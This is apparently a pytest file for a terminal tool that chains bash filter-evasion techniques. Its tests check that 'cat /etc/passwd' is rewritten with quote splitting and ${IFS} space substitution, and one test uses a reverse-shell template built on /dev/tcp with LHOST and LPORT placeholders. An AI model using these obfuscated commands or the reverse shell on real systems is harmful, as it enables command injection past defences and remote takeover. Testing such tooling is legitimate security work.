"""Headless tests for the UI-independent WorkbenchController and helpers."""
from __future__ import annotations

from bash_evasiv_tui.controller import (
    WorkbenchController,
    find_placeholder_span,
    first_placeholder_span,
    placeholder_spans,
)


def _controller(registry) -> WorkbenchController:
    return WorkbenchController(registry, user_extensions=False)


def test_initial_state_and_preview(registry):
    ctrl = _controller(registry)
    assert ctrl.command == "cat /etc/passwd"
    assert ctrl.preview_text == "cat /etc/passwd"
    assert ctrl.current_result is not None and ctrl.current_result.ok
    assert "尚未应用技术" in ctrl.status_text()


def test_toggle_technique_and_remove_step(registry):
    ctrl = _controller(registry)
    assert ctrl.toggle_technique("quote_single", True)
    assert ctrl.preview_text == "c'a't /e't'c/p'a's's'w'd'"
    assert ctrl.toggle_technique("space_ifs_braces", True)
    assert ctrl.preview_text == "c'a't${IFS}/e't'c/p'a's's'w'd'"
    assert ctrl.chain == ["quote_single", "space_ifs_braces"]
    ctrl.remove_chain_step(0)
    assert ctrl.chain == ["space_ifs_braces"]
    assert ctrl.preview_text == "cat${IFS}/etc/passwd"


def test_filters_recommendations_and_scope(registry):
    ctrl = _controller(registry)
    ctrl.toggle_filter("space_filtered", True)
    ids = [item.technique_id for item in ctrl.current_recommendation.items]
    assert ids[0] == "space_ifs_braces"
    assert ctrl.visible_recommendation_slots()
    assert ctrl.recommendation_summary()
    rows = ctrl.scope_rows()
    assert rows and rows[0].filter_id == "space_filtered"
    assert ctrl.apply_scope_option("space_filtered", "command_name@final")
    assert ctrl.scope_rows()[0].scope.option_value == "command_name@final"
    assert "整条命令" not in ctrl.status_text() or "命令名" in ctrl.status_text()


def test_strategy_and_template_commands(registry):
    ctrl = _controller(registry)
    ctrl.apply_strategy_by_id("space_keyword")
    assert ctrl.chain == ["quote_single", "space_ifs_braces", "var_unset"]
    assert "${IFS}" in ctrl.preview_text
    template = registry.templates[0]
    assert ctrl.apply_template_command(template.id) == template.command
    assert ctrl.command == template.command


def test_shell_compatibility_and_length_limit(registry):
    ctrl = _controller(registry)
    ctrl.toggle_technique("rev_herestring", True)
    ctrl.set_shell("dash")
    assert "不兼容 dash" in ctrl.status_text()
    assert ctrl.set_length_limit(10)
    ctrl.toggle_filter("length_limit", True)
    assert "超过上限 10" in ctrl.status_text()


def test_placeholder_helpers():
    text = "bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1"
    spans = placeholder_spans(text)
    assert len(spans) == 2
    assert first_placeholder_span(text) == spans[0]
    assert find_placeholder_span(text, spans[0][0], spans[0][1], forward=True) == spans[1]
    assert find_placeholder_span(text, spans[1][0], spans[1][1], forward=False) == spans[0]
    assert first_placeholder_span("no placeholders") is None
